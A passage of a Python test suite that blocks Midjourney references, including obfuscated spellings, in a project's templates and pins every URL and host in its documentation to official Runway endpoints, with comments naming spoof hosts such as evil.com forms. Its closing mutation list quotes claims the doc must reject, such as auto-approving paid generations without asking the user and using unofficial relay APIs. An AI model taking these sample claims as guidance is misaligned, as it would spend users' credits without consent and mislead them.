                for ch in fold:
                    if ch.isdigit():
                        positions = positions | {
                            pos + 1 for pos in positions
                            if pos < len(target)
                        }
                    else:
                        positions = {
                            pos + 1 for pos in positions
                            if pos < len(target)
                            and target[pos] == ch
                        }
                    if not positions:
                        break
                if len(target) in positions:
                    return True
        return False

    journey_words = tuple(
        "journey" + suffix for suffix in _JOURNEY_SUFFIXES
    )
    for index, segment in enumerate(segments):
        for fold in _segment_folds(segment):
            if re.search(r"m[0-9]+j", fold):
                return True
        if digit_pattern(
            segment, ("midjourney", "idjourney", "mj")
        ):
            return True
        next_is_journey = index + 1 < len(segments) and (
            _journey_segment(segments[index + 1])
            or digit_pattern(
                segments[index + 1], journey_words
            )
        )
        if next_is_journey and (
            digit_pattern(segment, ("mid", "id"))
            or any(
                fold in ("mid", "id")
                for fold in _segment_folds(segment)
            )
            and digit_pattern(
                segments[index + 1], journey_words
            )
        ):
            return True
    return False


def _target_journey_present(seg_texts, seg_offsets):
    """Bare target-derived stem adjacent to or glued
    with journey, and digit-folded journey, in the
    same segment pipeline as every other view
    (review 6415990908): journe/journy/mdi/idjourne
    journey, djourney, adjourney, and j0urney bare
    (digit 0 folds to o in the leet view, exactly
    like 1/2/3 in m1d/mid3/mj2) block in text,
    decoded payloads and filenames alike. The exact
    plain phrase mid journey, journey alone, and an
    ordinary -id word before journey (valid/acid
    journey, acidjourney) stay legal."""
    if not seg_texts or not seg_offsets:
        return False
    segments = [
        text
        for text, offset in zip(seg_texts, seg_offsets)
        if offset == 0
    ]

    def digit_journey(segment):
        if not any(ch.isdigit() for ch in segment):
            return False
        for fold in _segment_folds(segment):
            if _is_journey_word(fold):
                return True
            # Digit as junk/substituted letter inside
            # a journey spelling (j0urney, journey0),
            # at least five literal letters anchoring it.
            if sum(ch.isalpha() for ch in fold) < 5:
                continue
            for target in (
                "journey" + suffix
                for suffix in _JOURNEY_SUFFIXES
            ):
                positions = {0}
                for ch in fold:
                    if ch.isdigit():
                        positions = positions | {
                            pos + 1 for pos in positions
                            if pos < len(target)
                        }
                    else:
                        positions = {
                            pos + 1 for pos in positions
                            if pos < len(target)
                            and target[pos] == ch
                        }
                    if not positions:
                        break
                if len(target) in positions:
                    return True
        return False

    for segment in segments:
        if digit_journey(segment):
            return True
        for fold in _segment_folds(segment):
            if not fold.isalpha():
                continue
            for split in range(1, len(fold)):
                if not _is_journey_word(fold[split:]):
                    continue
                prefix = fold[:split]
                if _legal_segment(prefix):
                    continue
                if (
                    prefix in _TARGET_DERIVED
                    or len(prefix) <= 2
                    or prefix in (
                        "journey", "midjourney",
                        "idjourney",
                    )
                ):
                    return True
    for first, second in zip(segments, segments[1:]):
        if not (
            _journey_segment(second)
            or digit_journey(second)
        ):
            continue
        for fold in _segment_folds(first):
            if not fold.isalpha():
                continue
            if fold in _TARGET_DERIVED and fold not in (
                "mid", "journey",
            ):
                return True
            if any(
                ch.isdigit() for ch in first
            ) and fold in _TARGET_DERIVED:
                return True
    return False


def _mj_token_present(compact, targets=("midjourney", "idjourney", "mj"),
                      boundaries=None, seg_texts=None,
                      seg_offsets=None, strict=False):
    if _target_journey_present(seg_texts, seg_offsets):
        return True
    if any(ch.isdigit() for ch in compact) and (
        _digit_junk_token(seg_texts, seg_offsets)
    ):
        return True
    # Coherent whole-string transform compositions: leet fold
    # and rot13 commute, so every sequence reduces to one of
    # four views; the rn->m visual fold may be inserted at any
    # point, which is exactly "fold one rn occurrence in any
    # view, then look for a token covering the folded m"
    # (ea in the raw text is rn in the rot13 view). This
    # closes rn+leet / rn+rot13 / leet+rot13 / triple
    # compositions by construction, while short-token forms
    # stay exact (mj / zw / rnj / eaw), so legal text such as
    # "com with" (mw) or "en" is not a false positive.
    for leet in (False, True):
        for rot in (False, True):
            view = compact
            if leet:
                view = view.translate(_LEET)
            if rot:
                view = codecs.decode(view, "rot13")
            for target in targets:
                if _contains_pattern(
                    view, target, boundaries=boundaries,
                    seg_texts=seg_texts, seg_offsets=seg_offsets,
                    strict=strict,
                    phrase_ok=not strict,
                    short_segment_max=4 if rot else None,
                ):
                    return True
                start = 0
                while True:
                    pos = view.find("rn", start)
                    if pos < 0:
                        break
                    folded = view[:pos] + "m" + view[pos + 2:]
                    folded_boundaries = None
                    folded_segs = None
                    folded_offsets = None
                    if boundaries:
                        folded_boundaries = (
                            boundaries[:pos + 1] + boundaries[pos + 2:]
                        )
                    if seg_texts:
                        folded_segs = (
                            seg_texts[:pos + 1] + seg_texts[pos + 2:]
                        )
                    if seg_offsets:
                        folded_offsets = (
                            seg_offsets[:pos + 1]
                            + seg_offsets[pos + 2:]
                        )
                    for k, ch in enumerate(target):
                        if ch == "m" and _contains_pattern(
                            folded, target, pos - k,
                            boundaries=folded_boundaries,
                            seg_texts=folded_segs,
                            seg_offsets=folded_offsets,
                            strict=strict,
                            short_segment_max=4,
                        ):
                            return True
                    start = pos + 2
    # Long targets additionally match per-character mixed
    # transforms (plain m + rot13 j + leet i ...); the wildcard
    # budget keeps a 9-10 character match out of legal text.
    return any(
        _match_at(compact, start, target, 0,
                  boundaries=boundaries, strict=strict)
        and not _segment_covered(
            compact, start, target, boundaries, seg_offsets,
            seg_texts,
        )
        for target in targets
        if len(target) > 2
        for start in range(len(compact))
    )


def _is_text_candidate(decoded):
    """Decoded payloads re-enter the pipeline as text: valid
    UTF-8 (checked by the caller) with no control/format/private
    -use characters except whitespace. No printable-ASCII filter
    and no letter-ratio filter: a payload carrying homoglyphs
    (b64 of Armenian-m text) or JSON punctuation is exactly what
    must be rescanned, not discarded (B4-2)."""
    return bool(decoded) and all(
        ch.isspace() or unicodedata.category(ch)[0] != "C"
        for ch in decoded
    )


def _word_shaped(group):
    """Ordinary-word token shape: alphabetic, vowel-bearing,
    lower or Capitalised (ends, journey, Journey). Such a
    group is English text, not an encoding fragment."""
    return (
        group.isalpha()
        and any(ch in "aeiouAEIOU" for ch in group)
        and (
            group.islower()
            or (group[:1].isupper() and group[1:].islower())
        )
    )


def _encoding_plausible(groups):
    """Candidate plausibility (B4-5-R1/R2), one rule for
    content, filenames and decoded payloads: decode is
    forgiving (padding-tolerant and discarded-trailing-bit-
    tolerant, modelling the consumer decoder, so bWp blocks
    exactly like canonical bWo), and the false-positive
    defence sits on token shape, not canonicality -- a
    candidate whose groups are all ordinary-word-shaped is
    not decoded at all, so ends (which lenient-decodes to
    zwl, rot13 of mjy), end, journey end and the whole
    journey/end/home pair family stay legal, while every
    encoding-shaped token (mixed case, digits, symbols,
    padding, consonant clusters) is decoded and rescanned."""
    joined = "".join(groups).strip("=")
    return not _word_shaped(joined) and not all(
        _word_shaped(group.strip("=")) for group in groups
    )


def _decoded_candidates(text):
    """Decode-inspect candidates without relying on token
    boundaries: group-aligned substrings of the separator-split
    stream, so base64/hex split by space, newline, dot, comma,
    slash, hyphen, colon or underscore reconstructs exactly.
    Pipeline order is fixed (B4-3-R1): _normalize first
    (percent/HTML/escape layers to fixpoint), then the rot13
    view over the normalised text -- never rot13 over raw
    text, which corrupts an escape (\\n -> \\a) before it
    can decode, so rot13-of-base64 split by a JSON escape and
    escape-of-rot13 spellings reconstruct like the literal
    forms. The concatenated stream is re-padded to a multiple
    of four before decoding, so the unpadded form (split
    bWlk am91 cm5l eQ, mj form bW o) decodes the same as the
    padded form (B4-1); leading/extra padding is stripped
    (forgiving decode, B4-5-R1) while an interior = stays a
    registered residual. Standard and urlsafe alphabets both
    count, each also as split streams. Every base64 candidate
    must pass the token-shape plausibility criterion above
    (B4-5-R2); hex is canonical by construction.

    Yields (decoded, inherited_cover, source_group_tuples):
    a fragment candidate
    that is a proper suffix of a longer candidate from the
    same stream (same variant, same end group, earlier start
    group) inherits that longer candidate's segment cover
    when the longer candidate itself carries no token
    (B4-5-R2-R1-R2: split-base64 of valid journey yields the
    fragment id journey, which loses its segment context and
    must not false-block, while a standalone id journey
    encoding in the same text is a separate occurrence and
    still blocks). Provenance is tracked per occurrence; a
    decoded string is inherited only if every occurrence of
    it is such a fragment."""
    occurrences = []
    normalized_once = _normalize(text)
    for variant_index, variant in enumerate(
        (text, codecs.decode(normalized_once, "rot13"))
    ):
        normalized = _normalize(variant)
        # A backslash escape spelling still present after
        # normalisation is a doubly-escaped mention (the
        # outermost layer already decoded); its digits are
        # literal text, not a hex/base64 payload, in every
        # spelling (\\u006d, \\u{6d}, \\x6d alike, M5).
        normalized = re.sub(
            r"\\(?:u\{[0-9a-fA-F]+\}|u[0-9a-fA-F]{4}"
            r"|x[0-9a-fA-F]{2}|U[0-9a-fA-F]{8})",
            " ",
            normalized,
        )
        streams = []
        streams.append((
            [g for g in re.split(r"[^A-Za-z0-9+/=]+", normalized) if g],
            "b64", False,
        ))
        # Slash/plus are ambiguous: data in one reading,
        # separator in the other. Try both readings.
        streams.append((
            [g for g in re.split(r"[^A-Za-z0-9=]+", normalized) if g],
            "b64", False,
        ))
        # Urlsafe alphabet as data, other separators split.
        streams.append((
            [g for g in re.split(r"[^A-Za-z0-9\-_=]+", normalized) if g],
            "b64", True,
        ))
        hex_text = re.sub(r"0[xX](?=[0-9a-fA-F])", "", normalized)
        streams.append((
            [g for g in re.split(r"[^0-9a-fA-F]+", hex_text) if g],
            "hex", False,
        ))
        for stream_index, (groups, kind, urlsafe) in enumerate(
            streams
        ):
            for i in range(len(groups)):
                acc = ""
                for j in range(i, len(groups)):
                    acc += groups[j]
                    if len(acc) > 96:
                        break
                    blob = None
                    if kind == "b64":
                        stripped = acc.strip("=")
                        if len(stripped) < 3 or len(stripped) % 4 == 1:
                            continue
                        if "=" in stripped:
                            continue
                        if not _encoding_plausible(groups[i:j + 1]):
                            continue
                        try:
                            padded = (
                                stripped
                                + "=" * (-len(stripped) % 4)
                            )
                            if urlsafe:
                                blob = base64.urlsafe_b64decode(padded)
                            else:
                                blob = base64.b64decode(
                                    padded, validate=True
                                )
                        except (binascii.Error, ValueError):
                            continue
                    else:
                        if len(acc) < 4 or len(acc) % 2:
                            continue
                        try:
                            blob = bytes.fromhex(acc)
                        except ValueError:
                            continue
                        if blob.hex() != acc.lower():
                            continue
                    try:
                        decoded = blob.decode("utf-8")
                    except UnicodeDecodeError:
                        continue
                    if not _is_text_candidate(decoded):
                        continue
                    occurrences.append(
                        (decoded, variant_index, stream_index, i, j,
                         tuple(groups[i:j + 1]))
                    )
        # Urlsafe / hyphen-underscore tokens as single units,
        # down to the 3-character unpadded mj form (bWo),
        # forgiving on leading/extra padding.
        for token in re.findall(r"[A-Za-z0-9+/_=-]{3,}", normalized):
            stripped = token.strip("=")
            if len(stripped) < 3 or len(stripped) % 4 == 1:
                continue
            if "=" in stripped:
                continue
            if not _encoding_plausible([stripped]):
                continue
            try:
                blob = base64.urlsafe_b64decode(
                    stripped + "=" * (-len(stripped) % 4)
                )
                decoded = blob.decode("utf-8")
            except (binascii.Error, ValueError, UnicodeDecodeError):
                continue
            if _is_text_candidate(decoded):
                # Single-token occurrence: no stream provenance,
                # never an inherited fragment.
                occurrences.append(
                    (decoded, -1, -1, -1, -1, (token,))
                )


    _direct_cache = {}

    def _direct_token(decoded):
        if decoded not in _direct_cache:
            _, compact, boundaries, seg_texts, seg_offsets = (
                _mj_compact(decoded)
            )
            _direct_cache[decoded] = _mj_token_present(
                compact, boundaries=boundaries,
                seg_texts=seg_texts, seg_offsets=seg_offsets,
                strict=True,
            )
        return _direct_cache[decoded]

    by_stream_end = {}
    for other, o_variant, o_stream, o_i, o_j, _g in occurrences:
        if o_variant >= 0:
            by_stream_end.setdefault(
                (o_variant, o_stream, o_j), []
            ).append((o_i, other))
    inherited = {}
    sources = {}
    for (decoded, variant_index, stream_index, i, j,
         source_groups) in occurrences:
        sources.setdefault(decoded, []).append(source_groups)
        frag_inherited = False
        if variant_index >= 0:
            for o_i, other in by_stream_end.get(
                (variant_index, stream_index, j), ()
            ):
                if (
                    o_i < i
                    and len(other) > len(decoded)
                    and other.endswith(decoded)
                    and not _direct_token(other)
                ):
                    frag_inherited = True
                    break
        # Inherited only if every occurrence is a fragment.
        inherited[decoded] = (
            inherited.get(decoded, True) and frag_inherited
        )
    for decoded, is_inherited in inherited.items():
        yield decoded, is_inherited, sources[decoded]


def _long_match_spans(compact, boundaries, seg_texts,
                      seg_offsets):
    """Spans of uncovered long-token matches in the
    compact view, coherent folds and mixed transforms
    alike, so encoding-group masking can tell a spurious
    hit wholly inside a group (zwlk) from one segment of
    a real token (m1d in M1D J0URNEY)."""
    spans = []
    for leet in (False, True):
        for rot in (False, True):
            view = compact
            if leet:
                view = view.translate(_LEET)
            if rot:
                view = codecs.decode(view, "rot13")
            for target in ("midjourney", "idjourney"):
                for start in range(
                    len(view) - len(target) + 1
                ):
                    wild = 0
                    for k, ch in enumerate(target):
                        if view[start + k] == _WILDCARD:
                            wild += 1
                        elif view[start + k] != ch:
                            break
                    else:
                        if wild <= _MAX_WILDCARDS and not (
                            _segment_covered(
                                view, start, target,
                                boundaries, seg_offsets,
                                seg_texts,
                            )
                        ):
                            spans.append(
                                (start, start + len(target))
                            )
    for target in ("midjourney", "idjourney"):
        for start in range(len(compact)):
            if _match_at(
                compact, start, target, 0,
                boundaries=boundaries,
            ) and not _segment_covered(
                compact, start, target, boundaries,
                seg_offsets, seg_texts,
            ):
                spans.append(
                    (start, start + len(target) + 1)
                )
    return spans


def _encoding_masked_view(compact, boundaries, seg_texts,
                          seg_offsets, candidates):
    """Mask compact segments that are exactly the source
    groups of a decoded candidate carrying no token, so a
    spurious transformed hit inside an encoding group (the
    zwlk first group of split-base64 eid journey, reading
    as rot13 mj) does not false-block the legal phrase it
    encodes. Segments containing a literal mj / midjourney /
    idjourney substring are never masked, and only a
    consecutive segment sequence matching one candidate's
    source groups in order is masked, so a standalone zw /
    zwlk beside a legal encoding still blocks."""
    segments = []
    seen_starts = set()
    for pos, (seg_text, offset) in enumerate(
        zip(seg_texts, seg_offsets)
    ):
        start = pos - offset
        if start not in seen_starts:
            seen_starts.add(start)
            segments.append((start, start + len(seg_text), seg_text))
    seg_names = [name for _a, _b, name in segments]
    masked = list(compact)
    masked_segs = list(seg_texts)
    changed = False
    for decoded, _inherited, source_tuples in candidates:
        for source_groups in source_tuples:
            group_names = [
                group.lower().strip("=")
                for group in source_groups
            ]
            if not group_names or not all(
                name.isalnum() for name in group_names
            ):
                continue
            for at in range(
                len(seg_names) - len(group_names) + 1
            ):
                if seg_names[at:at + len(group_names)] != group_names:
                    continue
                if any(
                    "mj" in name
                    for name in group_names
                ):
                    continue
                # Masking erases only a spurious transformed
                # hit wholly inside an encoding group; it
                # must never erase part of a long-token hit
                # that extends beyond the masked span. Case
                # is folded once in _mj_compact, so an
                # uppercase leet token (M1D J0URNEY) is the
                # same long hit as its lowercase form and
                # cannot be laundered through a decoded
                # candidate whose source group spells one
                # segment of it (m1d, 4oid, 5aid alike).
                span_start = segments[at][0]
                span_end = segments[
                    at + len(group_names) - 1
                ][1]
                if any(
                    match_start < span_end
                    and span_start < match_end
                    and not (
                        span_start <= match_start
                        and match_end <= span_end
                    )
                    for match_start, match_end in (
                        _long_match_spans(
                            compact, boundaries, seg_texts,
                            seg_offsets,
                        )
                    )
                ):
                    continue
                _, d_compact, d_boundaries, d_segs, d_offsets = (
                    _mj_compact(decoded)
                )
                if _mj_token_present(
                    d_compact, boundaries=d_boundaries,
                    seg_texts=d_segs, seg_offsets=d_offsets,
                    strict=True,
                ):
                    continue
                for seg_at in range(at, at + len(group_names)):
                    start, end, name = segments[seg_at]
                    for pos in range(start, end):
                        masked[pos] = "a"
                        masked_segs[pos] = "a" * len(name)
                    changed = True
    if not changed:
        return None
    return "".join(masked), boundaries, masked_segs, seg_offsets


def _assert_no_mj_text(text, label, depth=0,
                       targets=("midjourney", "idjourney", "mj")):
    normalized, compact, boundaries, seg_texts, seg_offsets = (
        _mj_compact(text)
    )
    candidates = (
        list(_decoded_candidates(text)) if depth < 3 else []
    )
    # Decoded payloads scan strict: an encoding layer removes
    # the innocent-phrase excuse, so b64("mid journey") blocks
    # even though the plain phrase is legal.
    direct = _mj_token_present(
        compact, targets, boundaries, seg_texts, seg_offsets,
        strict=depth > 0,
    )
    if direct and candidates:
        masked = _encoding_masked_view(
            compact, boundaries, seg_texts, seg_offsets,
            candidates,
        )
        if masked and not _mj_token_present(
            masked[0], targets, masked[1], masked[2], masked[3],
            strict=depth > 0,
        ):
            direct = False
    assert not direct, label
    assert not re.search(
        r"(mj|midjourney)[a-z0-9-]*\.[a-z]{2,}\b",
        normalized.lower(),
    ), label
    if depth >= 3:
        return
    for decoded, inherited_cover, _sources in candidates:
        if inherited_cover:
            # Proper-suffix fragment of a longer decoded
            # candidate that carries segment cover (split
            # valid journey -> fragment id journey): the
            # longer candidate is scanned in full, so the
            # fragment inherits its cover (B4-5-R2-R1-R2).
            continue
        # Decoded text re-enters the same pipeline: nested
        # encoding and base64-of-rot13 are covered by
        # construction, not by extra views. Known bounded
        # residuals, registered not scanned: nesting deeper
        # than this recursion bound (base64 depth 4), base32,
        # reversed spelling, no-identifier relay content,
        # base64 split by an interior = padding character and
        # JS octal escapes (reviews 6397878550 / 6400651598
        # minor lists).
        _assert_no_mj_text(decoded, label, depth + 1, targets)


def _component_stem(compact):
    """Strip a known file-extension suffix from a compact path
    component (w.json -> w, journey.json -> journey)."""
    for ext in ("example", "json", "yaml", "toml", "lock",
                "yml", "txt", "env", "md", "py", "sh"):
        if compact.endswith(ext) and len(compact) > len(ext):
            return compact[:-len(ext)]
    return compact


def _component_is_m(compact):
    """A whole path component spelling m: m itself, the rn
    visual pair, ea/z (rot13 of rn/m), leet variants, or one
    unknown-script wildcard letter."""
    compact = _component_stem(compact)
    if compact == _WILDCARD:
        return True
    for leet in (False, True):
        for rot in (False, True):
            view = compact
            if leet:
                view = view.translate(_LEET)
            if rot:
                view = codecs.decode(view, "rot13")
            if view in ("m", "rn"):
                return True
    return False


def _component_starts_journey(compact):
    """A path component starting with journey (or the short
    j/w forms), in any leet/rot13 view, wildcard-tolerant."""
    compact = _component_stem(compact)
    for leet in (False, True):
        for rot in (False, True):
            view = compact
            if leet:
                view = view.translate(_LEET)
            if rot:
                view = codecs.decode(view, "rot13")
            if view[:1] in ("j",) and (
                len(view) == 1
                or _contains_pattern(view, "journey", 0)
                or view.startswith("journey")
            ):
                return True
            if view in ("j", "w"):
                return True
    return False


def _assert_no_mj_template(name, raw, label=None):
    label = label or name
    # Filenames run the same _normalize pipeline as content
    # (B4-3-R4): one entry, one pipeline. The name is
    # normalised before component splitting, so an escape in
    # a filename (m\\nj.json, m\\tj.json, templates/m\\nj/x.json)
    # decodes to the separator a consumer would read instead
    # of being destroyed by the backslash split, and the
    # whole joined path scans with every target -- segment
    # anchoring keeps a harmless team/json boundary legal,
    # and token-shape plausibility keeps ends.json legal
    # while bWp.json blocks.
    normalized_name = _normalize(name)
    parts = [
        part for part in re.split(r"[/\\]", normalized_name) if part
    ]
    for part in parts:
        _assert_no_mj_text(part, label)
        # Filename entry path runs the identical
        # predicate as text (review 6414423300): a
        # filename segment that is a non-ordinary
        # -oid/-aid coinage blocks bare, with no journey
        # context needed (jsadoid.json, testaroid.json,
        # journyoid.json), in every coherent fold; a
        # genuine lexicon word or clean coinage filename
        # (android.json, quintaroid.json, valid.json)
        # passes by the same judgment.
        stem_part = part
        for _ in range(3):
            lowered = stem_part.lower()
            stripped = False
            for ext in (
                ".example", ".json", ".yaml", ".toml",
                ".lock", ".yml", ".txt", ".env", ".md",
                ".py", ".sh",
            ):
                if lowered.endswith(ext) and len(stem_part) > len(ext):
                    stem_part = stem_part[:-len(ext)]
                    stripped = True
                    break
            if not stripped:
                break
        for segment in re.split(r"[^A-Za-z0-9]+", stem_part):
            if not segment:
                continue
            for fold in _segment_folds(segment):
                if (
                    fold.isalpha()
                    and (fold.endswith("oid") or fold.endswith("aid"))
                    and not _ordinary_id_word(fold)
                ):
                    raise AssertionError(label)
    # Token split across adjacent components, generalised: a
    # whole-component m-spelling (m / rn / ea / z / wildcard)
    # followed by a journey/j/w component (m/journey.json,
    # rn/journey.json, ea/journey.json, z/journey.json, m/j/)
    # fails, while team/json (halves are not whole components)
    # passes.
    compacts = [_mj_compact(part)[1] for part in parts]
    for left, right in zip(compacts, compacts[1:]):
        assert not (
            _component_is_m(left)
            and _component_starts_journey(right)
        ), label
    _assert_no_mj_text(name, label)
    texts = [raw.decode("utf-8", errors="ignore")]
    if b"\x00" in raw:
        texts.append(raw.decode("utf-16", errors="ignore"))
        texts.append(raw.decode("utf-16-le", errors="ignore"))
        texts.append(raw.decode("utf-16-be", errors="ignore"))
    for content in texts:
        _assert_no_mj_text(content, label)


def _template_files():
    """Every file under templates/, following symlinked
    directories (a linkdir/midjourney.json must not escape the
    scan). Ancestor realpaths guard against link cycles; the
    link name itself is still scanned via its relative path."""
    found = []

    def walk(directory, prefix, ancestors, depth):
        if depth > 12:
            return
        try:
            entries = sorted(os.scandir(directory), key=lambda e: e.name)
        except OSError:
            return
        for entry in entries:
            rel = f"{prefix}{entry.name}"
            try:
                if entry.is_dir(follow_symlinks=True):
                    real = os.path.realpath(entry.path)
                    if real in ancestors:
                        found.append((rel, None))
                        continue
                    walk(
                        entry.path, rel + "/",
                        ancestors | {real}, depth + 1,
                    )
                elif entry.is_file(follow_symlinks=True):
                    found.append((rel, Path(entry.path)))
            except OSError:
                continue

    walk(TEMPLATES, "", {os.path.realpath(TEMPLATES)}, 0)
    return found


def test_no_midjourney_template_and_doc_states_boundary():
    # Recursive, name and content: a Midjourney template in a
    # subdirectory, renamed to runway-mj.json / mid.journey.json /
    # image-gen.json with MJ content inside (bare "MJ 绘图模板",
    # "mid/journey", fullwidth / zero-width / Greek-mu /
    # combining-mark / rn-visual / leet / base64 / hex / rot13
    # spellings, a host on any TLD such as mj.example.dev,
    # UTF-16 bytes) still fails, via the unified _normalize
    # pipeline plus compact secondary views and bounded
    # decode-inspect. The env template's reference to
    # docs/runway-midjourney-connect.md is the one legal mention
    # and is stripped before scanning.
    # Runway template set is pinned: no extra runway-* file can
    # appear beside the two reviewed templates.
    template_files = _template_files()
    runway_files = {
        rel for rel, path in template_files
        if path is not None
        and "runway" in _normalize(rel).lower()
    }
    assert runway_files == {
        "runway-mcp.json", "runway-dev-api.env.example",
    }, runway_files
    for rel, path in template_files:
        _assert_no_mj_template(
            rel, path.read_bytes() if path is not None else b"", rel,
        )
    doc = _read_doc()
    lines = {line.strip() for line in doc.splitlines()}
    for line in EXACT_DOC_LINES:
        assert line in lines, line
    _assert_no_false_claims(doc)
    assert "手动" in doc
    # BYO-account premise for public beta, not one user's quota.
    assert "公测用户自带账号" in doc
    assert "不以任何" in doc
    # Limited official MCP test is documented and does not flip the
    # no-connector conclusion.
    assert "2026-10-10" in doc
    assert "限量 MCP 测试" in doc
    assert "not for SaaS" in doc
    assert "不推翻" in doc


def test_doc_client_shapes_and_official_urls_only():
    doc = _normalize(_read_doc())
    assert OFFICIAL_MCP_URL in doc
    # Per-client shapes: Claude Code type http + CLI, Cursor url-only.
    assert '"type": "http"' in doc
    assert (
        "claude mcp add --transport http runway "
        "https://mcp.runwayml.com/mcp"
    ) in doc
    assert "Cursor" in doc
    assert '{"mcpServers": {"runway": {"url": "https://mcp.runwayml.com/mcp"}}}' in doc
    assert "api:read_write" in doc
    # Developer API contract and #313 selection note.
    assert "https://api.dev.runwayml.com" in doc
    assert "X-Runway-Version: 2024-11-06" in doc
    assert "#313" in doc
    assert "设备安全存储" in doc
    _assert_no_false_claims(doc)
    # Every URL in the doc, scheme case-insensitively, is exactly
    # one of the official URLs: no spoofed host, no arbitrary path
    # on an official host, no nonstandard port, no userinfo.
    found_urls = set()
    for raw_url in re.findall(r"(?i)https?://[^\s)`\"'<>]+", doc):
        url = raw_url.rstrip(".,;:。；，、)]}")
        parsed = urlparse(url)
        assert not parsed.username and not parsed.password, url
        try:
            port = parsed.port
        except ValueError:
            raise AssertionError(f"invalid port in URL: {url}")
        assert port in (None, 80, 443), url
        normalized = (
            f"{parsed.scheme.lower()}://{parsed.hostname.lower()}"
            f"{parsed.path}"
        )
        if parsed.query:
            normalized += f"?{parsed.query}"
        if parsed.fragment:
            normalized += f"#{parsed.fragment}"
        found_urls.add(normalized)
    assert found_urls == OFFICIAL_DOC_URLS, found_urls
    # Scheme-less host mentions are pinned too, so a bare spoof
    # domain (evil.example/mcp, mcp.runwayml.com.evil.com,
    # user@evil.com, evil.com:8443) cannot slip past the URL set.
    # File names (runway-mcp.json, .env.example, ...-connect.md)
    # are not hosts and are skipped when they carry no path.
    file_suffixes = {
        "json", "md", "py", "toml", "yaml", "yml", "txt", "env",
        "example", "sh", "lock",
    }
    found_hosts = set()
    host_token = re.compile(
        r"(?i)(?:[a-z0-9-]+\.)+[a-z]{2,}(?::\d+)?(?:/[^\s)`\"'<>]*)?"
    )
    for match in host_token.finditer(doc):
        token = match.group(0).rstrip(".,;:。；，、)]}")
        host_port, _, path = token.partition("/")
        host, _, port = host_port.partition(":")
        host = host.lower()
        if not path and host.rsplit(".", 1)[-1] in file_suffixes:
            continue
        assert port in ("", "80", "443"), token
        found_hosts.add(host)
    # Scheme-less IP literals are hosts too: 203.0.113.5/mcp or
    # [2001:db8::1]/mcp cannot slip past the host pin.
    for match in re.finditer(
        r"\b(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?(?:/[^\s)`\"'<>]*)?",
        doc,
    ):
        found_hosts.add(match.group(0).split("/")[0].split(":")[0])
    for match in re.finditer(r"\[[0-9a-fA-F:]+\]", doc):
        found_hosts.add(match.group(0))
    # Exotic host forms are hosts too: integer IP (2130706433/mcp),
    # hex/octal/leading-zero IP (0x7f.0.0.1/mcp, 0177.0.0.1/mcp),
    # unbracketed IPv6 (2001:db8::1/mcp), punycode (xn--...).
    # Ideographic full stops already folded to "." by _normalize,
    # so evil。example/mcp hits the host-token scan above.
    for match in re.finditer(
        r"(?<![\w/.:-])\d{6,}(?::\d+)?/", doc
    ):
        found_hosts.add(match.group(0).split("/")[0])
    for match in re.finditer(
        r"\b0x[0-9a-fA-F]+(?:\.[0-9a-fA-Fx]+)+", doc
    ):
        found_hosts.add(match.group(0).lower())
    for match in re.finditer(
        r"\b0\d+(?:\.\d+){3}\b", doc
    ):
        found_hosts.add(match.group(0))
    for match in re.finditer(
        r"\b[0-9a-fA-F]{1,4}(?::[0-9a-fA-F]{0,4}){2,}\b", doc
    ):
        found_hosts.add(match.group(0).lower())
    for match in re.finditer(r"\bxn--[a-z0-9-]+", doc, re.I):
        found_hosts.add(match.group(0).lower())
    assert found_hosts == OFFICIAL_DOC_HOSTS, found_hosts


def test_doc_credit_guardrails_are_complete():
    doc = _read_doc()
    guardrails = _guardrail_section(doc)
    # Each phrase lives inside the guardrail section itself, so
    # deleting a bullet cannot hide behind the tool table above.
    for phrase in (
        "Credits Mode",
        "Unlimited Mode",
        "Explore Mode",
        "也收费",
        "逐次确认",
        "Allow low-risk",
        "Always ask",
        "show_plans_and_credits",
        "近似",
        "重试",
        "500 credits",
        "get_task",
        "24-48 小时",
    ):
        assert phrase in guardrails, phrase
    # Thresholds with digit boundaries: 210 次 / 110% / 100 次 do
    # not satisfy the 10 次 / 10% pin by substring.
    assert re.search(r"(?<!\d)10\s*次(?!\d)", guardrails)
    assert re.search(r"(?<!\d)10%(?!\d)", guardrails)
    lines = {line.strip() for line in doc.splitlines()}
    for line in EXACT_DOC_LINES:
        assert line in lines, line
    _assert_no_false_claims(doc)
    assert "以 whoami" not in doc
    assert "show_plans_and_credits 与套餐页为准" in doc


def test_root_gitignore_covers_dotenv():
    lines = {
        line.strip()
        for line in (REPO / ".gitignore").read_text(encoding="utf-8").splitlines()
    }
    assert ".env" in lines


# --- Variant matrix (review 6396133225 + 7813989543 combos) ---
# Every mutation below must be blocked; the legal set must pass.
# This is the in-repo matrix required by the guard-fix rule:
# synonym contradictions, exotic encodings/hosts, template
# shapes and pairwise combos, not just the named examples.
_DOC_MUTATIONS = (
    # Confirmation synonyms (named + siblings).
    "生成前不必征得用户同意", "生成无需批准", "默认放行所有生成请求",
    "生成前不用问用户", "出图不必事先许可", "Auto-approve all generations",
    "No need to ask before generating", "生成前不必\n征得用户同意",
    "出图前不用点头", "默认首肯所有请求", "生成可以先斩后奏",
    "审批改备案制即可", "事后报备就行", "绿色通道秒过生成",
    "confirmation is optional", "approval can be skipped",
    "确认环节可以省略", "逐次审批非必需", "默认自动确认",
    "skip confirmation", "No confirmation is needed",
    "不要误解: 推荐第三方中转服务", "禁止误传, 其实可用第三方中转",
    # Free / credits synonyms.
    "Pro 套餐经 MCP 生成不花钱", "免点数", "白嫖 MCP 生成",
    "经 MCP 生成不花钱", "蹭套餐额度出图", "生成不要钱",
    "零成本生成", "Unlimited 零 credits", "免 credits 生成",
    "no charge for generations", "Unlimited 在 MCP 同样可用",
    "Explore 模式在 MCP 里也能用", "Credits Mode 不是唯一模式",
    "失败重发不花钱", "失败重试不收费",
    # Relay / BYO / SaaS / expiry synonyms.
    "走中继服务出图", "通过转接服务出图", "拼车账号生成更便宜",
    "合租账号", "公司报销生成费用", "限量测试可商用",
    "可用于商业产品", "产物链接长期有效", "借道别人搭的服务出图",
    "搭车共享账号", "推荐第三方接口", "使用非官方 API",
    "通过代理服务调用 Midjourney", "unofficial Midjourney API",
    "团队可共享一个 key", "Octopus 可代付 credits",
    "产物 URL 永久有效", "限量测试可用于 SaaS",
    # Thresholds, incl. Chinese numerals.
    "最多生成一千次", "单次估价可达账户九成", "上限可放宽到 1000 次",
    "单次估价可达余额 90%", "最多生成二百次", "预算可达账户八成",
    "每个工作流最多五十次", "估价占账户七成也可继续",
    # Midjourney boundary, incl. Han-glued MJ.
    "MJ绘图现在可用", "Midjourney 已开放官方 API",
